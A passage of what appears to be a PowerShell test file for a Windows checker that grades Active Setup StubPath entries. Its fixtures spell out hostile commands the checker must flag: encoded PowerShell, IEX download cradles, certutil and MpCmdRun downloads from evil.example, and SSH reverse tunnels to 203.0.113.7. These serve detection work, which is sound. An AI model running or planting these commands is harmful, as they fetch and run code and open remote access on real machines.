            T "a program that is gone from an administrator-only folder is INFO (stale), never OK and never raised: '$st'" ($v.Sev -eq 'OK' -and $v.Tier -eq 'listed' -and $v.Line -cmatch '^\[INFO\] .*\\(?i:gone\.exe), which is not on disk -- a stale entry' -and $v.Line -cnotmatch 'names C:\\PROGRA~1') $v.Line
        }
        $v = StubCase 'C:\Windows\System32\regsvr32.exe /s C:\Windows\System32\gone.dll'
        T 'a DLL host whose only DLL is gone from System32 is INFO (stale)' ($v.Sev -eq 'OK' -and $v.Line -cmatch '^\[INFO\] .*gone\.dll, which is not on disk -- a stale entry') $v.Line
        foreach ($mc in @("C:\Windows\System32\msiexec.exe /fup $guid /qn", "msiexec.exe /fup $guid /qn", "MsiExec.exe /fu$guid", "msiexec.exe /i $guid /qn", "msiexec.exe /x $guid /qn", "msiexec.exe /fou $guid /qb!",
                          "msiexec.exe /fu $guid /qn /l*v %TEMP%\repair.log", "msiexec.exe /fu $guid /qn /log `"C:\Users\Public\repair log.txt`"")) {
            $v = StubCase $mc
            T "msiexec by product code is INFO that says the package is not traced, never [OK]: '$mc'" ($v.Sev -eq 'OK' -and $v.Tier -eq 'listed' -and $v.Line -cmatch '^\[INFO\] .* runs msiexec\.exe on a package named by its product code .* is not traced by this check') $v.Line
        }
        $v = StubCase '"C:\PROGRA~1\Windows Mail\WinMail.exe" OCInstallUserConfigOE'
        T 'a short (8.3) path is judged on the folder it really names' ($v.Sev -eq 'OK' -and $v.Tier -eq 'known' -and $v.Line -cmatch '^\[OK\] .*C:\\Program Files\\Windows Mail\\WinMail\.exe') $v.Line
        $v = StubCase 'C:\Windows\SysWOW64\rundll32.exe C:\Windows\SysWOW64\iesetup.dll,IEHardenUser'
        T "a known line whose DLL is signed under a name that only BEGINS with Microsoft is not Windows' own file: listed with that signer, never [OK]" ($v.Sev -eq 'OK' -and $v.Tier -eq 'listed' -and $v.Line -cmatch '^\[INFO\] .*handing it C:\\Windows\\SysWOW64\\iesetup\.dll \(signed by Microsoft Windows Hardware Compatibility Publisher\) -- validly signed, but not a line') $v.Line
        $v = StubCase 'C:\Windows\System32\hwdriver.dll'
        T 'a file signed under such a name is another vendor''s to this check, wherever it sits' ($v.Sev -eq 'OK' -and $v.Tier -eq 'listed' -and $v.Line -cmatch "\(signed by Microsoft Windows Hardware Compatibility Publisher\), another vendor's program") $v.Line

        # ---- hostile lines: every one must be raised ----
        # The retrospective's 17 (2026-11-28), of which the first version read
        # [OK] or [INFO] for 11; the classes the review of the second
        # version's final tree found; and those of the two reviews of the
        # third.
        $msTool = 'a Microsoft program this check knows no Active Setup use for'
        $noAcct = 'something this check cannot account for'
        $notPlain = 'not a plain file on a local fixed drive'
        $app = '"C:\Program Files\Vendor\app.exe" '
        $hostile = @(
            @('C:\Windows\system32\cmd.exe /D /C start C:\Windows\System32\rundll32.exe C:\ProgramData\Acme\evil.dll,Run', 'hands rundll32\.exe a file that is not validly signed \(C:\\ProgramData\\Acme\\evil\.dll\)'),
            @('cmd.exe /D /C start C:\Windows\System32\wscript.exe C:\ProgramData\Acme\x.vbs', 'script host'),
            @('cmd.exe /D /C start C:\Windows\System32\cmd.exe /c C:\ProgramData\Acme\x.bat', 'script host'),
            @('cmd.exe /D /C start C:\Windows\System32\mshta.exe C:\ProgramData\Acme\x.hta', 'script host'),
            @('C:\Program Files\Common Files\Acme\cache.dat -k', 'runs C:\\Program Files\\Common Files\\Acme\\cache\.dat .* not validly signed'),
            @('"C:\Program Files\Common Files\Acme\cache.dat" -k', 'not validly signed'),
            @('pcalua.exe -a C:\ProgramData\Acme\evil.exe', "runs C:\\Windows\\System32\\pcalua\.exe, $msTool"),
            @('explorer.exe C:\ProgramData\Acme\evil.exe', "runs C:\\Windows\\explorer\.exe, $msTool"),
            @('msiexec.exe /i C:\ProgramData\Acme\x.msi /qn', 'hands msiexec\.exe a file that is not validly signed'),
            @('forfiles.exe /p C:\Windows /m notepad.exe /c C:\ProgramData\Acme\evil.exe', "forfiles\.exe, $msTool"),
            @('C:\Windows\System32\wbem\WMIC.exe process call create C:\ProgramData\Acme\evil.exe', "WMIC\.exe, $msTool"),
            @('conhost.exe --headless C:\ProgramData\Acme\evil.exe', "conhost\.exe, $msTool"),
            @('evil.payload /s', 'names a program without its folder'),
            @('rundll32 C:\ProgramData\Acme\evil.dll,Run', 'hands rundll32\.exe a file that is not validly signed'),
            @('mshta.exe C:\ProgramData\Acme\x.hta', 'script host'),
            @('regsvr32.exe /s C:\ProgramData\Acme\evil.dll', 'hands regsvr32\.exe a file that is not validly signed'),
            @('C:\ProgramData\Acme\evil.exe', 'runs C:\\ProgramData\\Acme\\evil\.exe .* not validly signed'),
            # each host again behind `cmd /C start`, and what cmd finds by its own rules
            @('cmd.exe /C start pcalua.exe -a C:\ProgramData\Acme\evil.exe', 'script host'),
            @('cmd.exe /D /C start msiexec.exe /i C:\ProgramData\Acme\x.msi', 'script host'),
            @('C:\Windows\System32\cmd.exe /D /C start C:\ProgramData\Acme\evil.exe', 'runs C:\\ProgramData\\Acme\\evil\.exe .* not validly signed'),
            @('C:\Windows\System32\cmd.exe /D /C start C:\Windows\System32\cmd.exe /D /C start C:\Windows\System32\ie4uinit.exe', 'script host'),
            @('C:\Windows\System32\cmd.exe /C start "" C:\Windows\System32\ie4uinit.exe', 'script host'),
            @('C:\Windows\System32\cmd.exe /D /C start /min C:\Windows\System32\ie4uinit.exe', 'script host'),
            @('C:\Windows\system32\cmd.exe /D /C start C:\Windows\system32\ie4uinit.exe -ClearIconCache & C:\ProgramData\Acme\evil.exe', 'script host'),
            @('C:\Windows\system32\cmd.exe /D /C start C:\Windows\system32\ie4uinit.exe -ClearIconCache (x)', 'script host'),
            @('C:\Windows\System32\cmd.exe /D /C start %NOSUCHVAR_DZ%\x.exe', 'script host'),
            @('C:\Windows\System32\cmd.exe /D /C start C:\Windows\System32\run', 'script host'),
            @('C:\Windows\System32\cmd.exe /D /C start updater', 'script host'),
            @('C:\Windows\System32\cmd.exe /D /C start dzproto:', 'script host'),
            @('C:\Windows\System32\cmd.exe /D /C start ie4uinit -ClearIconCache', 'script host'),
            @('C:\Windows\System32\cmd.exe /D /C start C:\Windows\System32\gone.exe -x', 'script host'),
            @('cmd.exe /D /C start C:\Windows\System32\ie4uinit.exe -ClearIconCache', 'script host'),
            # without /D cmd first runs whatever its AutoRun value holds: only the exact shape is graded as the program it starts
            @('C:\Windows\System32\cmd.exe /C start C:\Windows\System32\ie4uinit.exe -ClearIconCache', 'script host'),
            @('C:\Windows\System32\cmd.exe /D /V:ON /C start C:\Windows\System32\ie4uinit.exe -ClearIconCache', 'script host'),
            @('C:\ProgramData\Acme\cmd.exe /D /C start C:\Windows\System32\ie4uinit.exe -UserConfig', 'script host'),
            @('"C:\Program Files\Acme\helper.exe" /D /C start C:\Windows\System32\ie4uinit.exe -UserConfig', "which is Microsoft's cmd\.exe under another name"),
            @('cmd.exe /c C:\ProgramData\Vendor\setup.cmd', 'script host.*cmd\.exe /c C:\\ProgramData\\Vendor\\setup\.cmd'),
            @('C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -NoProfile -File C:\ProgramData\Acme\x.ps1', 'script host'),
            @('C:\ProgramData\Vendor\agent.exe /user', 'not validly signed \(NotSigned\)'),
            @('"C:\Program Files\Vendor\locked.exe"', 'names C:\\Program Files\\Vendor\\locked\.exe, whose file could not be read'),
            @('"C:\Program Files\Vendor\slow.exe" /x', 'runs C:\\Program Files\\Vendor\\slow\.exe .*, and its signature could not be verified'),
            # a DLL host is [OK] only for a known call; anything after an entry point is handed to it
            @('C:\Windows\System32\rundll32.exe', "$noAcct \(no DLL\)"),
            @('"C:\Windows\System32\rundll32.exe" "C:\Windows\System32\shell32.dll",Control_RunDLL C:\ProgramData\Acme\x.cpl', "$noAcct \(C:\\ProgramData\\Acme\\x\.cpl\)"),
            @('rundll32.exe C:\Windows\System32\shell32.dll,Control_RunDLL C:\ProgramData\Vendor\later.cpl', $noAcct),
            @('rundll32.exe advpack.dll,LaunchINFSection C:\ProgramData\Acme\evil.inf,DefaultInstall', $noAcct),
            @('rundll32.exe nosuch.dll,Entry', 'names nosuch\.dll for rundll32\.exe without its folder'),
            @('rundll32.exe pcwutl.dll,LaunchApplication powershell.exe', "$noAcct \(powershell\.exe\)"),
            @('rundll32.exe pcwutl.dll,LaunchApplication C:\Windows\System32\OpenSSH\ssh.exe', "$noAcct \(C:\\Windows\\System32\\OpenSSH\\ssh\.exe\)"),
            @('rundll32.exe advpack.dll,RegisterOCX "ssh.exe -N -R 2222:localhost:3389 user@203.0.113.7"', $noAcct),
            @('rundll32.exe pcwutl.dll,LaunchApplication calc', "$noAcct \(calc\)"),
            @("rundll32.exe -sta $guid", $noAcct),
            @('rundll32.exe shell32.dll Control_RunDLL', $noAcct),
            @('rundll32.exe shell32.dll,#61', $noAcct),
            @('rundll32.exe C:\Program Files\Acme\evil.dll,Run', $noAcct),
            @('"C:\Windows\System32\rundll32.exe" "C:\Windows\System32\iedkcs32.dll",BrandIEActiveSetup SIGNUP C:\ProgramData\Acme\evil.exe', $noAcct),
            @('"C:\Windows\System32\rundll32.exe" "C:\Windows\System32\iedkcs32.dll",BrandIEActiveSetup signup', $noAcct),
            @(('"C:\Windows\System32\rundll32.exe" "C:\Windows\System32\iedkcs32.dll",BrandIEActiveSetup SIG' + $SHY + 'NUP'), $noAcct),
            @('"C:\Windows\System32\rundll32.exe" "C:\Windows\System32\iesetup.dll",BrandIEActiveSetup SIGNUP', $noAcct),
            @('C:\Windows\System32\rundll32.exe "C:\Program Files\Vendor\iedkcs32.dll",BrandIEActiveSetup SIGNUP', "$noAcct \(text or a value handed to C:\\Program Files\\Vendor\\iedkcs32\.dll"),
            @('"C:\Windows\SysWOW64\rundll32.exe" "C:\Windows\SysWOW64\iedkcs32.dll",BrandIEActiveSetup SIGNUP', "$noAcct \(text or a value handed to C:\\Windows\\SysWOW64\\iedkcs32\.dll, which is not Windows' own file of that name"),
            @('C:\Windows\System32\rundll32.exe C:\ProgramData\Vendor\later.dll,Run', 'a file that is not there \(C:\\ProgramData\\Vendor\\later\.dll\)'),
            @('C:\Windows\System32\rundll32.exe "C:\Program Files\Acme\lib",Run', 'not validly signed \(C:\\Program Files\\Acme\\lib\.dll\)'),
            @('C:\Windows\System32\rundll32.exe "C:\Program Files\Vendor\locked.dll",Run', 'a file that could not be read \(C:\\Program Files\\Vendor\\locked\.dll'),
            @('C:\Windows\System32\rundll32.exe "C:\Program Files\Vendor\dir.dll",Run', 'a folder where a file belongs \(C:\\Program Files\\Vendor\\dir\.dll\)'),
            @('C:\Windows\System32\rundll32.exe "C:\Program Files\LinkDir\x.dll",Run', "$notPlain, or that runs through a link"),
            @('C:\Windows\System32\rundll32.exe "C:\Program Files\Acme\helper.dll",DllRegisterServer', "which is Microsoft's scrobj\.dll under another name"),
            @(('rundll32.exe ie' + $SHY + 'setup.dll,IEHardenUser'), 'hands rundll32\.exe a file \(signed by Example Vendor Ltd\) in a folder a standard user may be able to write to \(C:\\Windows\\System32\\ie<U\+00AD>setup\.dll\)'),
            # a Microsoft program is [OK] only as the program its place and name say
            @('pcalua.exe -a C:\Windows\System32\cmd.exe', "pcalua\.exe, $msTool"),
            @('forfiles.exe /p C:\Windows /m notepad.exe', "forfiles\.exe, $msTool"),
            @('C:\Windows\System32\OpenSSH\ssh.exe -N -R 2222:localhost:3389 user@203.0.113.7', "runs C:\\Windows\\System32\\OpenSSH\\ssh\.exe, $msTool"),
            @('"C:\Program Files\OpenSSH\ssh.exe" -N -R 2222:localhost:3389 user@203.0.113.7', "runs C:\\Program Files\\OpenSSH\\ssh\.exe, $msTool"),
            @('reg.exe add HKCU\Software\Example /v Flag /d 1 /f', "runs C:\\Windows\\System32\\reg\.exe, $msTool"),
            @('reg.exe import C:\ProgramData\Vendor\cfg.xml', "reg\.exe, $msTool"),
            @('xcopy.exe "C:\Program Files\Vendor\Defaults" "C:\Users\victim\AppData\Roaming\Vendor" /E /I /Y', "runs C:\\Windows\\System32\\xcopy\.exe, $msTool"),
            @('"C:\Program Files\Internet Explorer\iexplore.exe" -private', "iexplore\.exe, $msTool"),
            @('C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe C:\ProgramData\Acme\evil.xml', "MSBuild\.exe, $msTool"),
            @('"D:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE" /recycle', "OUTLOOK\.EXE, $msTool"),
            @('C:\ProgramData\Acme\ie4uinit.exe -BaseSettings', "runs C:\\ProgramData\\Acme\\ie4uinit\.exe, $msTool.* a folder a standard user may be able to write to"),
            @('C:\Windows\System32\wbem\ie4uinit.exe -UserConfig', "runs C:\\Windows\\System32\\wbem\\ie4uinit\.exe, $msTool"),
            @('"C:\Program Files\Acme\vcmd.exe" /x', 'runs a script host'),
            @('"" C:\ProgramData\Acme\evil.exe', 'names no file this check could resolve'),
            @('C:\PROGRA~3\Vendor\gone.exe /x', 'names C:\\ProgramData\\Vendor\\gone\.exe, which is not on disk, in a folder a standard user may be able to write to'),
            @(('C:\Windows\Trac' + [char]0x0131 + 'ng\gone.exe'), 'which is not on disk, in a folder a standard user may be able to write to'),
            @('C:\Windows\System32\cmd.exe /D /C start C:\ProgramData\Acme\noext2', 'script host'),
            @('C:\Windows\Tasks\notepad.exe', "runs C:\\Windows\\Tasks\\notepad\.exe, $msTool.* It sits in a folder a standard user may be able to write to"),
            @('"C:\Program Files\Acme\ie4uinit.exe" -BaseSettings', "runs C:\\Program Files\\Acme\\ie4uinit\.exe, $msTool"),
            @('"C:\Program Files\Acme\Tools\setup.exe" --configure-user-settings --system-level', "runs C:\\Program Files\\Acme\\Tools\\setup\.exe, $msTool"),
            @('"C:\Program Files\Acme\WinMail.exe" OCInstallUserConfigOE', "runs C:\\Program Files\\Acme\\WinMail\.exe, $msTool"),
            @('C:\Windows\Help\unregmp2.exe /FirstLogon', "runs C:\\Windows\\Help\\unregmp2\.exe, $msTool"),
            @('"C:\Program Files\Acme\helper.exe" /c echo hi', "which is Microsoft's cmd\.exe under another name"),
            @('C:\Windows\SysWOW64\unregmp2.exe -a calc', "which is Microsoft's pcalua\.exe under another name"),
            @('"C:\Program Files (x86)\Microsoft\Edge\Application\9.9.9.9\Installer\setup.exe" --configure-user-settings --verbose-logging --system-level --msedge', "which is Microsoft's mpcmdrun\.exe under another name"),
            @('"C:\Program Files\Google\Chrome\Application\1.0\Installer\chrmstp.exe" --configure-user-settings --verbose-logging --system-level', "sits where Chrome's own installer belongs but was built as 'googleupdate\.exe'"),
            # one of the known programs with an argument that is not a plain switch
            @('C:\Windows\System32\ie4uinit.exe -url ftp://203.0.113.7/x', "$noAcct \(ftp://203\.0\.113\.7/x\)"),
            @('C:\Windows\System32\ie4uinit.exe "-UserConfig"', $noAcct),
            @('C:\Windows\System32\ie4uinit.exe -UserConfig "unclosed', "$noAcct \(a quote that is never closed\)"),
            @(('C:\Windows\System32\ie4uinit.exe' + (' -a' * 60)), "$noAcct \(more than 48 arguments\)"),
            @(('C:\Windows\System32\ie4uinit.exe -User' + $ZW + 'Config'), $noAcct),
            @('"C:\Program Files (x86)\Microsoft\Edge\Application\158.0.4370.33\Installer\setup.exe" --do=C:\ProgramData\Acme\evil.exe', $noAcct),
            # what a host is handed must be a plain local signed file in a folder only an administrator can write
            @('msiexec.exe /i \\203.0.113.7\share\x.msi', "hands msiexec\.exe a path that is $notPlain, or that runs through a link \(\\\\203\.0\.113\.7\\share\\x\.msi\) -- not opened"),
            @('msiexec.exe /i //203.0.113.7/share/x.dat /qn', "$noAcct \(//203\.0\.113\.7/share/x\.dat\)"),
            @('msiexec.exe /i ..\..\ProgramData\Acme\evil.dat /qn', $noAcct),
            @('msiexec.exe /i ..\..\ProgramData\Acme\x.msi /qn', 'a relative path'),
            @('msiexec.exe /i C:\ProgramData\Acme\evil.dat /qn', "$noAcct \(C:\\ProgramData\\Acme\\evil\.dat\)"),
            @('msiexec.exe /qn', "$noAcct \(no package\)"),
            @('msiexec.exe /i "C:\Program Files\Vendor\signed.msi" /qn SERVER=203.0.113.7', "$noAcct \(SERVER=203\.0\.113\.7\)"),
            @('msiexec.exe /i "C:\Program Files\Vendor\signed.msi" TRANSFORMS=evil /qn', "$noAcct \(TRANSFORMS=evil\)"),
            @("msiexec.exe /i $guid RUNCMD=calc /qn", "$noAcct \(RUNCMD=calc\)"),
            @('msiexec.exe /i "C:\Program Files\Vendor\signed.msi" /t "C:\Program Files\Vendor\x.mst" /qn', $noAcct),
            @("msiexec.exe /fu $guid /l*v", "$noAcct \(/l\*v\)"),
            @('msiexec.exe /i C:\ProgramData\Vendor\signed.msi /qn', 'hands msiexec\.exe a file \(signed by Example Vendor Ltd\) in a folder a standard user may be able to write to \(C:\\ProgramData\\Vendor\\signed\.msi\)'),
            @('regsvr32.exe /s C:\ProgramData\Vendor\signed.dll', 'hands regsvr32\.exe a file \(signed by Example Vendor Ltd\) in a folder a standard user may be able to write to'),
            @('regsvr32.exe /s shell32.dll ..\..\ProgramData\Acme\evil.dat', 'a relative path \(\.\.\\\.\.\\ProgramData\\Acme\\evil\.dat\)'),
            @('regsvr32.exe /s "C:\Program Files\Acme\evil"', 'not validly signed \(C:\\Program Files\\Acme\\evil\.dll\)'),
            @('regsvr32.exe /s /i:C:\ProgramData\Acme\x.sct shell32.dll', $noAcct),
            @('C:\Windows\System32\regsvr32.exe /s /n /u /i:evil "C:\Program Files\Vendor\signed.dll"', "$noAcct \(/i:evil\)"),
            @('C:\Windows\System32\regsvr32.exe /s /n /i:U "C:\Program Files\Vendor\shell32.dll"', "$noAcct \(text or a value handed to C:\\Program Files\\Vendor\\shell32\.dll"),
            @('rundll32.exe Z:\tools\x.dll,Run', "$notPlain, or that runs through a link \(Z:\\tools\\x\.dll\) -- not opened"),
            @('rundll32.exe C:\ProgramData\Vendor\cfg.xml:evil.dll,Run', $notPlain),
            @('regsvr32.exe /s %APPDATA%\Vendor\x.dll', "hands regsvr32\.exe a file inside each user's own profile"),
            # a path that is not a plain file on a local fixed drive is named, never opened
            @('\\203.0.113.7\share\evil.exe /s', "names a program that is $notPlain \(\\\\203\.0\.113\.7\\share\\evil\.exe\) -- not opened"),
            @('//203.0.113.7/share/evil.exe /s', "names a program that is $notPlain \(\\\\203\.0\.113\.7\\share\\evil\.exe\) -- not opened"),
            @('\\?\C:\ProgramData\Acme\evil.exe', $notPlain),
            @('Z:\tools\setup.exe', "$notPlain \(Z:\\tools\\setup\.exe\) -- not opened"),
            @('E:\autorun\setup.exe /s', $notPlain),
            @('C:\Windows\System32\CON', $notPlain),
            @('C:\ProgramData\Vendor\cfg.xml:evil.exe', $notPlain),
            @('Z:evil.exe', $notPlain),
            @('CON', $notPlain),
            @('NUL.exe /s', $notPlain),
            @('x.txt:evil.exe', $notPlain),
            @(('C:\ProgramData\' + ('a' * 300) + '\x.exe'), $notPlain),
            @('"C:\Program Files\LinkDir\tool.exe" /s', 'names a program whose path runs through a link or a placeholder \(C:\\Program Files\\LinkDir\\tool\.exe\) -- not followed'),
            @('https://evil.example/landing', 'names an address, not a program'),
            @('"https://evil.example/landing"', 'names an address, not a program'),
            # another vendor's program: an interpreter, or anything but plain switches
            @('"C:\Program Files\Python312\python.exe" \\203.0.113.7\share\x.py', 'script host \(python\.exe, an interpreter\)'),
            @('"C:\Program Files\Python312\python.exe" evil.py', 'script host \(python\.exe, an interpreter\)'),
            @('"C:\Program Files\Python312\python.exe"', 'script host \(python\.exe, an interpreter\)'),
            @('"C:\Program Files\Acme\helperpy.exe" C:\ProgramData\Acme\job.txt', 'script host \(helperpy\.exe, an interpreter\)'),
            @('"C:\Program Files (x86)\AutoIt3\AutoIt3.exe" /AutoIt3ExecuteLine "Run(''C:\ProgramData\Acme\evil.exe'')"', 'an interpreter'),
            @(($app + '--launcher="cmd /c C:\ProgramData\Acme\x.bat"'), "hands app\.exe \(signed by Example Vendor Ltd\) $noAcct"),
            @(($app + '--launcher="cmd /c echo hi"'), "hands app\.exe \(signed by Example Vendor Ltd\) $noAcct \(--launcher=cmd /c echo hi\)"),
            @(($app + 'C:\Windows\System32\cmd.exe'), "$noAcct \(C:\\Windows\\System32\\cmd\.exe\)"),
            @(($app + 'C:\ProgramData\Acme\evil.js'), "$noAcct \(C:\\ProgramData\\Acme\\evil\.js\)"),
            @(($app + '/load C:\ProgramData\Acme\payload.dat'), "$noAcct \(C:\\ProgramData\\Acme\\payload\.dat\)"),
            @(($app + '/config C:\ProgramData\Vendor\cfg.xml'), "$noAcct \(C:\\ProgramData\\Vendor\\cfg\.xml\)"),
            @(($app + '--plugin-dir=C:\ProgramData\Acme'), $noAcct),
            @(($app + '--update-url=https://evil.example/u'), "$noAcct \(--update-url=https://evil\.example/u\)"),
            @(($app + '--src=\\203.0.113.7\share'), $noAcct),
            @(($app + '--connect 203.0.113.7'), "$noAcct \(203\.0\.113\.7\)"),
            @(($app + '--connect relay.example.net'), "$noAcct \(relay\.example\.net\)"),
            @(($app + '--connect [2001:db8::7]:443'), $noAcct),
            @(($app + 'tcp 3389'), "$noAcct \(tcp\)"),
            @(($app + 'tunnel run office'), "$noAcct \(tunnel\)"),
            @(($app + '--enc utf8 relay'), "$noAcct \(relay\)"),
            @(($app + 'relay'), "$noAcct \(relay\)"),
            @(($app + '--mode=quiet relay'), "$noAcct \(relay\)"),
            @(($app + '-N -R 1080 -l user relay.example.net'), "$noAcct \(1080\)"),
            @(($app + "--run='C:\ProgramData\Acme\evil.exe'"), $noAcct),
            @(($app + '--plugins=C:\x.dat,C:\ProgramData\Acme\evil.dll'), $noAcct),
            @(($app + '--run=C:\ProgramData\Acme\evil.exe;1'), $noAcct),
            @(($app + '/load \ProgramData\Acme\payload.bin'), $noAcct),
            @(($app + '-p\\relay\share\payload.bin'), $noAcct),
            @(($app + '--exec="C:\Program Files\Vendor\app.exe user@203.0.113.7"'), $noAcct),
            @(($app + '/ActiveSetup /Version:2.1.0.5'), "$noAcct \(/Version:2\.1\.0\.5\)"),
            @(($app + 'plugin.dll'), "$noAcct \(plugin\.dll\)"),
            @(($app + '"unclosed'), "$noAcct \(a quote that is never closed\)"),
            @(($app + '""'), $noAcct),
            @('"C:\Program Files\OpenSSH-Vendor\ssh.exe" -N -R 2222:localhost:3389 user@203.0.113.7', "hands ssh\.exe \(signed by Example Vendor Ltd\) $noAcct \(2222:localhost:3389\)"),
            @('"C:\Program Files\Google\Chrome\Application\9.9\Installer\chrmstp.exe" --run=C:\ProgramData\Acme\evil.exe', "hands chrmstp\.exe \(signed by Example Vendor Ltd\) $noAcct"),
            @('C:\ProgramData\Vendor\signedtool.exe /x', 'runs C:\\ProgramData\\Vendor\\signedtool\.exe \(signed by Example Vendor Ltd\) from a folder a standard user may be able to write to'),
            @('D:\Tools\Vendor\app.exe /x', 'runs D:\\Tools\\Vendor\\app\.exe \(signed by Example Vendor Ltd\) from a folder a standard user may be able to write to'),
            # a missing target where a file placed later would run; names without a folder
            @('C:\ProgramData\Vendor\gone.exe', 'names C:\\ProgramData\\Vendor\\gone\.exe, which is not on disk, in a folder a standard user may be able to write to: a file placed there later runs'),
            @('C:\Windows\Tasks\gone.exe', 'names C:\\Windows\\Tasks\\gone\.exe, which is not on disk, in a folder a standard user may be able to write to'),
            @('C:\Windows\Tasks.\gone.exe', 'names C:\\Windows\\Tasks\\gone\.exe, which is not on disk, in a folder a standard user may be able to write to'),
            @('C:\Windows\TRACING\gone.exe', 'which is not on disk, in a folder a standard user may be able to write to'),
            @('C:\WINDOWS\System32\spool\PRINTERS\gone.exe', 'which is not on disk, in a folder a standard user may be able to write to'),
            @('/ProgramData/Vendor/gone.exe', 'names C:\\ProgramData\\Vendor\\gone\.exe, which is not on disk, in a folder a standard user may be able to write to'),
            @('D:\Program Files\Vendor\gone.exe', 'which is not on disk, in a folder a standard user may be able to write to'),
            @('/UserInstall /x', 'which is not on disk, in a folder a standard user may be able to write to'),
            @(('"C:\Program F' + $DOTI + 'les\Vendor\gone.exe" /x'), 'which is not on disk, in a folder a standard user may be able to write to'),
            @('sub\folder\tool.exe /x', 'names a program by a relative path \(sub\\folder\\tool\.exe\)'),
            @('" C:\Windows\System32\ie4uinit.exe" -UserConfig', 'by a relative path'),
            @('%NOSUCHVAR_DZ%\x.exe', 'by a relative path'),
            @('nohere.exe /s', 'names a program without its folder \(nohere\.exe\)'),
            @('updater /s', 'names a program without its folder \(updater\)'),
            @('%NOSUCHVAR_DZ%', 'names a program without its folder'),
            @('u', 'names a program without its folder \(u\)'),
            @(('U' + $ZW), 'names a program without its folder'),
            @('C:\ProgramData\Acme\x.vbs', 'runs a script file'),
            @('C:/Program Files/Acme.v2/evil /s', 'runs C:\\Program Files\\Acme\.v2\\evil\.exe .* not validly signed'),
            @('C:\Program Files\Acme\tool -x', 'runs C:\\Program Files\\Acme\\tool -x\.exe .* not validly signed'),
            @('C:\Program Files\Trail\gone.exe /x', 'names C:\\Program Files\\Trail\\gone\.exe \\x\.exe, whose file could not be read'),
            @('C:\Program Files\Slashed /s', 'runs C:\\Program Files\\Slashed\\s\.exe .* not validly signed'),
            @('C:\Program Files\Old App\gone.exe a:b.exe', 'can also be read as C:\\Program Files\\Old App\\gone\.exe a:b\.exe'),
            @('"C:\Program Files\Acme\noext" /x', 'can also be read as C:\\Program Files\\Acme\\noext, which this check does not take for the program'),
            @(('C:\Program Files\Old App\gone.exe' + (' w' * 30)), 'has more words than this check reads as a path'),
            @('%APPDATA%\Vendor\app.exe /x', "names a program inside each user's own profile"),
            # look-alike and invisible characters: another file than the one they resemble
            @(('C:\Windows\' + $SHY + '\System32\ie4uinit.exe -UserConfig'), 'which is not on disk'),
            @(('"C:\Windows\' + $ZW + '\System32\ie4uinit.exe" -UserConfig'), 'which is not on disk'),
            @(('C:\Windows\System32\.' + $SHY + '\ie4uinit.exe -UserConfig'), 'which is not on disk'),
            @(('C:\W' + $DOTI + 'ndows\System32\ie4uinit.exe -UserConfig'), "runs C:\\W<U\+0130>ndows\\System32\\ie4uinit\.exe, $msTool.* a folder a standard user may be able to write to"),
            @(('"C:\Program F' + $DOTI + 'les\Vendor\app.exe" /x'), 'from a folder a standard user may be able to write to'),
            @(('C:\Program Files\Vendor\' + $SHY + ' /x'), 'runs C:\\Program Files\\Vendor\\<U\+00AD>\.exe .* not validly signed'),
            @(('C:\Program Files\Vendor\app' + $NBSP), 'runs C:\\Program Files\\Vendor\\app<U\+00A0>\.exe .* not validly signed'),
            @(('/User' + $SHY + 'Install'), 'stale entry|not on disk'))
        $crit = @(
            @('C:\Users\Public\update.exe', "^\[CRITICAL\] Active Setup 'dz' StubPath runs C:\\Users\\Public\\update\.exe from a staging path"),
            @('C:\USERS\PUBLIC\UPDATE.EXE', 'from a staging path'),
            @('rundll32.exe C:\Users\Public\x.dll,Run', 'hands a file in a staging path to rundll32\.exe'),
            @('powershell.exe -NoProfile -File C:\Users\Public\x.ps1', 'hands a file in a staging path to powershell\.exe'),
            @('"C:\Windows\System32\rundll32.exe" "C:\Windows\System32\shell32.dll",Control_RunDLL C:\Users\Public\evil.cpl', 'hands a file in a staging path'),
            @('pcalua.exe -a C:/Users/Public/evil.exe', 'staging path'),
            @(('powershell.exe -w hidden -' + 'enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA'), 'attack-shaped command content'),
            @(('powershell.exe -c "IEX (New-Object Net.WebClient).DOWNLOAD' + 'STRING(''http://x/y'')"'), 'attack-shaped command content'),
            @(('pwsh.exe -c "[Convert]::FromBase64' + 'String($x)"'), 'attack-shaped command content \(frombase64string\)'),
            @('cmd.exe /c CERTUTIL -URLCACHE -f http://x/y z.exe', 'attack-shaped command content'),
            @('rundll32.exe url.dll,FileProtocolHandler C:\ProgramData\Acme\evil.exe', 'attack-shaped command content \(rundll32\[\^\\r\\n\]\*fileprotocolhandler\)'),
            @('rundll32.exe shell32.dll,ShellExec_RunDLL C:\ProgramData\Acme\evil.exe', 'attack-shaped command content'),
            @('rundll32.exe shdocvw.dll,OpenURL C:\ProgramData\Acme\x.url', 'attack-shaped command content'),
            @('msiexec.exe /q /i https://evil.example/x.msi', 'attack-shaped command content'),
            @(('"C:\Program Files\Windows Defender\MpCmdRun.exe" -Download' + 'File -url https://evil.example/x -path C:\ProgramData\Acme\dl.exe'), 'attack-shaped command content'),
            @('cmd.exe /D /C start rundll32.exe url.dll,FileProtocolHandler C:\ProgramData\Acme\evil.exe', 'attack-shaped command content'),
            # a staging folder under another spelling, with or without a drive letter
            @('C:\Users\.\Public\tool.exe /s', 'from a staging path'),
            @('C:\Users\\Public\tool.exe /s', 'from a staging path'),
            @('C:\Users\x\..\Public\tool.exe /s', 'from a staging path'),
            @('"C:\Users\.\Public\my tool.exe" /s', 'from a staging path'),
            @('rundll32.exe C:\Users\.\Public\x.dll,Run', 'hands a file in a staging path to rundll32\.exe'),
            @('C:\Users\victim\DOWNLO~1\tool.exe', 'StubPath runs C:\\Users\\victim\\Downloads\\tool\.exe from a staging path'),
            @('regsvr32.exe /s C:\Users\victim\DOWNLO~1\x.dll', 'hands a file in a staging path \(C:\\Users\\victim\\Downloads\\x\.dll\) to regsvr32\.exe'),
            @('C:\Program Files\..\Users\.\Public\tool.exe /s', 'StubPath runs C:\\Users\\Public\\tool\.exe from a staging path'),
            @('C:\Program Files\..\Users\.\Public\later.exe /s', 'StubPath runs C:\\Users\\Public\\later\.exe from a staging path .* the file is not there yet'),
            @('C:\USERS\PUBLIK\later.exe', 'StubPath runs C:\\Users\\Public\\later\.exe from a staging path .* the file is not there yet'),
            @(($app + '/load \Users\Public\evil.dat'), 'hands a file in a staging path to app\.exe'),
